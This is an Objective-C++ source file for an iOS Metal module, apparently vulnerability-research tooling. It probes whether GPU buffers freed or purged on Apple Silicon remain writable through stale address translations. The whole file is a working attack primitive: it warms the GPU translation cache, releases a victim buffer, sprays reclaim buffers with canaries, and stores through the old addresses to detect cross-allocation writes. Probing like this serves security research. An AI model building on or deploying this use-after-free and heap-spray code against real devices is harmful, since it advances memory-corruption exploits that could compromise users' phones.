// UATCandidateProbes.mm
// Offline-built arm64e iOS module. Pure public Metal + Foundation APIs.
// Drives ordinary Metal buffer map/unmap and raw-address compute stores on a fixed
// command queue, with a non-crash CPU canary oracle that separates unambiguous
// stale-translation writes from legitimate VA re-mapping.

#import "UATCandidateProbes.h"
#include <mach/mach_time.h>
#include <unistd.h>
#include <vector>
#include <algorithm>
#include <atomic>

static NSString* const kProbeShader = @R"MSL(
#include <metal_stdlib>
using namespace metal;

kernel void uat_probe_store(const device uint64_t* addrs [[buffer(0)]],
                            constant uint64_t& baseValue [[buffer(1)]],
                            constant uint32_t& count [[buffer(2)]],
                            uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    uint64_t a = addrs[tid];
    if ((a & 7ull) != 0) return;
    device uint64_t* p = (device uint64_t*)(uintptr_t)a;
    *p = baseValue + (uint64_t)tid;
}

kernel void uat_probe_touch(const device uint64_t* addrs [[buffer(0)]],
                            constant uint32_t& count [[buffer(1)]],
                            device uint64_t* sink [[buffer(2)]],
                            uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    uint64_t a = addrs[tid];
    if ((a & 7ull) != 0) return;
    device uint64_t* p = (device uint64_t*)(uintptr_t)a;
    uint64_t v = *p;
    // Ensure the load cannot be optimized out and lands in a live bound buffer.
    sink[tid] = v ^ (uint64_t)tid;
}
)MSL";

namespace {

constexpr uint64_t kPageSize        = 0x4000ULL; // 16 KB
constexpr uint64_t kCanaryTag       = 0xC0DE000000000000ULL;
constexpr uint64_t kProbeTag        = 0x57A1000000000000ULL; // top 16 bits = 0x57A1
constexpr uint64_t kTagMask         = 0xFFFF000000000000ULL;
constexpr uint64_t kTrialMask       = 0x0000FFFF00000000ULL;

struct ProbePipelines {
    id<MTLDevice> device = nil;
    id<MTLComputePipelineState> storePSO = nil;
    id<MTLComputePipelineState> touchPSO = nil;
    id<MTLBuffer> addrListBuf = nil;
    id<MTLBuffer> sinkBuf = nil;
    uint32_t capacityPages = 0;
    bool ready = false;
};

static ProbePipelines gPipelines;

static bool EnsurePipelines(id<MTLDevice> device, uint32_t neededPages) {
    if (gPipelines.ready && gPipelines.device == device && gPipelines.capacityPages >= neededPages) {
        return true;
    }
    NSError* err = nil;
    id<MTLLibrary> lib = [device newLibraryWithSource:kProbeShader options:nil error:&err];
    if (!lib) {
        NSLog(@"[UATProbe] newLibraryWithSource failed: %@", err);
        return false;
    }
    id<MTLFunction> fStore = [lib newFunctionWithName:@"uat_probe_store"];
    id<MTLFunction> fTouch = [lib newFunctionWithName:@"uat_probe_touch"];
    if (!fStore || !fTouch) return false;
    id<MTLComputePipelineState> pStore = [device newComputePipelineStateWithFunction:fStore error:&err];
    if (!pStore) { NSLog(@"[UATProbe] store PSO failed: %@", err); return false; }
    id<MTLComputePipelineState> pTouch = [device newComputePipelineStateWithFunction:fTouch error:&err];
    if (!pTouch) { NSLog(@"[UATProbe] touch PSO failed: %@", err); return false; }

    uint32_t cap = std::max<uint32_t>(neededPages, 64);
    id<MTLBuffer> addrBuf = [device newBufferWithLength:(cap * sizeof(uint64_t)) options:MTLResourceStorageModeShared];
    id<MTLBuffer> sBuf = [device newBufferWithLength:(cap * sizeof(uint64_t)) options:MTLResourceStorageModeShared];
    if (!addrBuf || !sBuf) return false;

    gPipelines.device = device;
    gPipelines.storePSO = pStore;
    gPipelines.touchPSO = pTouch;
    gPipelines.addrListBuf = addrBuf;
    gPipelines.sinkBuf = sBuf;
    gPipelines.capacityPages = cap;
    gPipelines.ready = true;
    return true;
}

// Returns: 1 = completed OK, 0 = Metal command buffer error, -1 = timeout.
static int RunStoreBatch(id<MTLCommandQueue> queue,
                         const uint64_t* addrs,
                         uint32_t count,
                         uint64_t baseValue,
                         uint32_t timeoutMs,
                         bool touchOnly,
                         id<MTLBuffer> mapVictimForWarm = nil) {
    if (count == 0) return 1;
    uint64_t* dst = (uint64_t*)gPipelines.addrListBuf.contents;
    memcpy(dst, addrs, (size_t)count * sizeof(uint64_t));

    id<MTLCommandBuffer> cb = [queue commandBuffer];
    if (!cb) return 0;
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!enc) return 0;
    if (touchOnly) {
        [enc setComputePipelineState:gPipelines.touchPSO];
        [enc setBuffer:gPipelines.addrListBuf offset:0 atIndex:0];
        [enc setBytes:&count length:sizeof(count) atIndex:1];
        [enc setBuffer:gPipelines.sinkBuf offset:0 atIndex:2];
    } else {
        [enc setComputePipelineState:gPipelines.storePSO];
        [enc setBuffer:gPipelines.addrListBuf offset:0 atIndex:0];
        [enc setBytes:&baseValue length:sizeof(baseValue) atIndex:1];
        [enc setBytes:&count length:sizeof(count) atIndex:2];
    }
    // Declaring mapVictimForWarm makes Metal map the victim into THIS queue's GPU address space
    // (verified on Apple Silicon: subsequent unbound command buffers on the same queue can access it).
    // We only do this during warmup, NEVER during the post-release probe store.
    if (mapVictimForWarm != nil) {
        [enc useResource:mapVictimForWarm usage:(touchOnly ? MTLResourceUsageRead : MTLResourceUsageWrite)];
    }
    [enc dispatchThreads:MTLSizeMake(count, 1, 1)
      threadsPerThreadgroup:MTLSizeMake(std::min(count, 64u), 1, 1)];
    [enc endEncoding];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [cb addCompletedHandler:^(id<MTLCommandBuffer> /*b*/) {
        dispatch_semaphore_signal(sem);
    }];
    [cb commit];

    int64_t ns = (int64_t)std::max<uint32_t>(timeoutMs, 1) * 1000000LL;
    long w = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, ns));
    if (w != 0) return -1;
    return (cb.status == MTLCommandBufferStatusCompleted) ? 1 : 0;
}

static inline uint64_t MakeCanary(uint32_t reclaimIdx, uint32_t pageIdx) {
    return kCanaryTag | ((uint64_t)(reclaimIdx & 0xFFFF) << 16) | (uint64_t)(pageIdx & 0xFFFF);
}

static inline uint64_t MakeProbeBase(uint32_t trial) {
    return kProbeTag | ((uint64_t)(trial & 0xFFFF) << 16);
}

} // namespace

extern "C" UATCandidateConfig UATMakeDefaultConfig(UATProbeMode mode) {
    UATCandidateConfig c{};
    c.mode = (uint32_t)mode;
    c.trials = 100;
    c.victimBytes = 64 * 1024;       // 4 x 16KB pages (per-paddr GMMU path, count <= 63)
    c.reclaimCount = 128;
    c.warmIterations = 3;
    c.timeoutMs = 250;
    c.delayAfterReclaimUs = 0;
    c.keepQueueAcrossTrials = YES;
    return c;
}

extern "C" UATCandidateResult UATRunCandidateProbe(UATCandidateConfig cfg) {
    UATCandidateResult res{};
    res.firstStaleTrial = UINT64_MAX;
    res.firstStaleGpuVA = 0;
    res.firstStaleReclaimGpuVA = 0;
    res.firstStaleValueFound = 0;

    if (cfg.victimBytes < kPageSize || (cfg.victimBytes % kPageSize) != 0) cfg.victimBytes = 64 * 1024;
    if (cfg.reclaimCount == 0) cfg.reclaimCount = 64;
    if (cfg.warmIterations == 0) cfg.warmIterations = 1;
    if (cfg.timeoutMs == 0) cfg.timeoutMs = 200;

    id<MTLDevice> device = MTLCreateSystemDefaultDevice();
    if (!device) { NSLog(@"[UATProbe] No Metal device"); return res; }
    const uint32_t pageCount = cfg.victimBytes / (uint32_t)kPageSize;
    if (!EnsurePipelines(device, pageCount)) return res;

    const double t0 = [NSDate timeIntervalSinceReferenceDate];

    // Pre-build the fixed list of page-base offsets within a victim buffer.
    std::vector<uint64_t> offsets(pageCount);
    for (uint32_t i = 0; i < pageCount; ++i) offsets[i] = (uint64_t)i * kPageSize;

    id<MTLCommandQueue> probeQueue = [device newCommandQueue];
    if (!probeQueue) return res;

    const uint32_t trialTagMax = (cfg.trials > 0xFFFF) ? 0xFFFF : cfg.trials;


    for (uint32_t trial = 0; trial < trialTagMax; ++trial) {
        @autoreleasepool {
            res.trialsRun++;

            std::vector<uint64_t> victimVAs(pageCount, 0);
            __weak id<MTLBuffer> weakVictim = nil;
            bool warmSucceeded = false;

            // 1-3. Victim lifecycle strictly inside its own autoreleasepool so unmap/dealloc completes
            //      deterministically at pool drain BEFORE we spray reclaim buffers.
            {
                @autoreleasepool {
                    id<MTLBuffer> victim = [device newBufferWithLength:cfg.victimBytes options:MTLResourceStorageModeShared];
                    if (victim) {
                        weakVictim = victim;
                        const uint64_t vbase = victim.gpuAddress;
                        for (uint32_t i = 0; i < pageCount; ++i) victimVAs[i] = vbase + offsets[i];

                        volatile uint64_t* vcontents = (volatile uint64_t*)victim.contents;
                        for (uint32_t i = 0; i < pageCount; ++i) vcontents[i * (kPageSize / 8)] = 0;

                        // 2. Map victim into probeQueue's GPU address space + warm GMMU TLB via raw-address stores.
                        const uint64_t warmBase = 0x9E11000000000000ULL | ((uint64_t)(trial & 0xFFFF) << 16);
                        bool warmOK = true;
                        for (uint32_t w = 0; w < cfg.warmIterations; ++w) {
                            int st = RunStoreBatch(probeQueue, victimVAs.data(), pageCount, warmBase, cfg.timeoutMs, false, victim);
                            if (st != 1) { warmOK = false; break; }
                        }
                        if (warmOK) {
                            int stT = RunStoreBatch(probeQueue, victimVAs.data(), pageCount, warmBase, cfg.timeoutMs, true, victim);
                            if (stT != 1) warmOK = false;
                        }
                        if (warmOK) {
                            for (uint32_t i = 0; i < pageCount; ++i) {
                                if (vcontents[i * (kPageSize / 8)] != (warmBase + i)) { warmOK = false; break; }
                            }
                        }
                        if (warmOK) {
                            // 3. Trigger release/unmap of victim while keeping probeQueue alive (same ctx/ASID).
                            if (cfg.mode == kUATProbeModePurgeVolatile) {
                                [victim setPurgeableState:MTLPurgeableStateVolatile];
                            } else if (cfg.mode == kUATProbeModePurgeEmpty) {
                                [victim setPurgeableState:MTLPurgeableStateEmpty];
                            }
                            warmSucceeded = true;
                        }
                    }
                    victim = nil;
                }
            }

            if (!warmSucceeded) {
                res.warmFailed++;
                probeQueue = [device newCommandQueue];
                continue;
            }
            if (weakVictim != nil) {
                res.releaseDeferred++;
            }
            res.warmSuccess++;

            // 4. Immediately spray reclaim buffers (same size class -> high chance of reusing freed P pages)
            //    and write a unique canary at every 16KB page start.
            NSMutableArray<id<MTLBuffer>>* reclaim = [NSMutableArray arrayWithCapacity:cfg.reclaimCount];
            std::vector<uint64_t> rGVA(cfg.reclaimCount, 0);
            std::vector<uint64_t> rLen(cfg.reclaimCount, 0);
            const uint32_t wordsPerPage = (uint32_t)(kPageSize / 8);

            for (uint32_t j = 0; j < cfg.reclaimCount; ++j) {
                id<MTLBuffer> rb = [device newBufferWithLength:cfg.victimBytes options:MTLResourceStorageModeShared];
                if (!rb) break;
                volatile uint64_t* p = (volatile uint64_t*)rb.contents;
                for (uint32_t i = 0; i < pageCount; ++i) {
                    p[i * wordsPerPage] = MakeCanary(j, i);
                }
                rGVA[j] = rb.gpuAddress;
                rLen[j] = rb.length;
                [reclaim addObject:rb];
            }
            const uint32_t actualReclaim = (uint32_t)reclaim.count;

            if (cfg.delayAfterReclaimUs > 0) {
                usleep(cfg.delayAfterReclaimUs);
            }

            // Sanity check: verify canaries were not clobbered by anything before our probe store runs.
            uint32_t preClobbers = 0;
            for (uint32_t j = 0; j < actualReclaim; ++j) {
                id<MTLBuffer> rb = reclaim[j];
                volatile uint64_t* p = (volatile uint64_t*)rb.contents;
                for (uint32_t i = 0; i < pageCount; ++i) {
                    uint64_t expected = MakeCanary(j, i);
                    if (p[i * wordsPerPage] != expected) {
                        preClobbers++;
                        p[i * wordsPerPage] = expected;
                    }
                }
            }
            res.cpuClobbersBeforeProbe += preClobbers;

            // 5. Optional negative control: swap in a brand-new command queue (fresh/cold ASID) before probe.
            id<MTLCommandQueue> activeQueue = probeQueue;
            if (cfg.mode == kUATProbeModeColdTLBControl) {
                activeQueue = [device newCommandQueue];
            }

            // 6. Probe store to OLD victim VAs using raw integer addresses (no MTLBuffer retain, NO useResource!).
            const uint64_t probeBase = MakeProbeBase(trial);
            int pst = RunStoreBatch(activeQueue, victimVAs.data(), pageCount, probeBase, cfg.timeoutMs, false, nil);

            bool anyCanaryModified = false;
            if (pst < 0) {
                res.probeTimeouts++;
                probeQueue = [device newCommandQueue];
            } else if (pst == 0) {
                res.probeGpuFaults++;
                // Recreate on fault: a faulted Metal queue/context may be permanently broken.
                probeQueue = [device newCommandQueue];
            } else {
                res.probeCompleted++;
                if (!cfg.keepQueueAcrossTrials || cfg.mode == kUATProbeModeColdTLBControl) {
                    probeQueue = [device newCommandQueue];
                }
            }

            // 7. Scan reclaim canaries at page-start slots for our magic values (only meaningful when probe completed).
            bool trialHadStale = false;
            bool trialHadAmbiguous = false;
            if (pst == 1) {
                for (uint32_t j = 0; j < actualReclaim; ++j) {
                    id<MTLBuffer> rb = reclaim[j];
                    volatile uint64_t* p = (volatile uint64_t*)rb.contents;
                    for (uint32_t i = 0; i < pageCount; ++i) {
                        uint64_t got = p[i * wordsPerPage];
                        if (got == MakeCanary(j, i)) continue; // untouched canary
                        anyCanaryModified = true;

                        if ((got & kTagMask) != kProbeTag) continue;
                        uint32_t foundTrial = (uint32_t)((got & kTrialMask) >> 16);
                        uint32_t foundSlot  = (uint32_t)(got & 0xFFFFULL);
                        if (foundTrial != (trial & 0xFFFF) || foundSlot >= pageCount) {
                            res.otherTrialMagicHits++;
                            continue;
                        }

                        const uint64_t targetV = victimVAs[foundSlot];
                        const uint64_t rStart = rGVA[j];
                        const uint64_t rEnd   = rStart + rLen[j];
                        if (targetV >= rStart && targetV < rEnd) {
                            res.vaReuseAmbiguousHits++;
                            trialHadAmbiguous = true;
                        } else {
                            res.staleHits++;
                            trialHadStale = true;
                            if (res.firstStaleTrial == UINT64_MAX) {
                                res.firstStaleTrial = (uint64_t)trial;
                                res.firstStaleGpuVA = targetV;
                                res.firstStaleReclaimGpuVA = rStart + (uint64_t)i * kPageSize;
                                res.firstStaleValueFound = got;
                            }
                        }
                    }
                }
                if (!anyCanaryModified && preClobbers == 0) {
                    res.cleanMisses++;
                }
            }
            if (trialHadStale) res.trialsWithStaleHit++;
            (void)trialHadAmbiguous;
        } // @autoreleasepool drains per-trial temporaries
    }

    res.elapsedMs = ([NSDate timeIntervalSinceReferenceDate] - t0) * 1000.0;
    return res;
}

extern "C" NSString* UATFormatCandidateResult(const UATCandidateResult& r) {
    return [NSString stringWithFormat:
        @"trials=%u warmOK=%u warmFail=%u relDefer=%u | probeOK=%u cleanMiss=%u gpuFault=%u timeout=%u | "
         "STALE_HITS=%u (trials=%u) | vaReuseAmbig=%u otherTrial=%u preClobber=%u | "
         "firstStale=(trial:%@ va:%@ reclaimGVA:%@ val:%@) | %.1f ms",
        r.trialsRun, r.warmSuccess, r.warmFailed, r.releaseDeferred,
        r.probeCompleted, r.cleanMisses, r.probeGpuFaults, r.probeTimeouts,
        r.staleHits, r.trialsWithStaleHit,
        r.vaReuseAmbiguousHits, r.otherTrialMagicHits, r.cpuClobbersBeforeProbe,
        r.firstStaleTrial == UINT64_MAX ? @"none" : @(r.firstStaleTrial),
        r.firstStaleTrial == UINT64_MAX ? @"-" : [NSString stringWithFormat:@"0x%llx", r.firstStaleGpuVA],
        r.firstStaleTrial == UINT64_MAX ? @"-" : [NSString stringWithFormat:@"0x%llx", r.firstStaleReclaimGpuVA],
        r.firstStaleTrial == UINT64_MAX ? @"-" : [NSString stringWithFormat:@"0x%llx", r.firstStaleValueFound],
        r.elapsedMs];
}
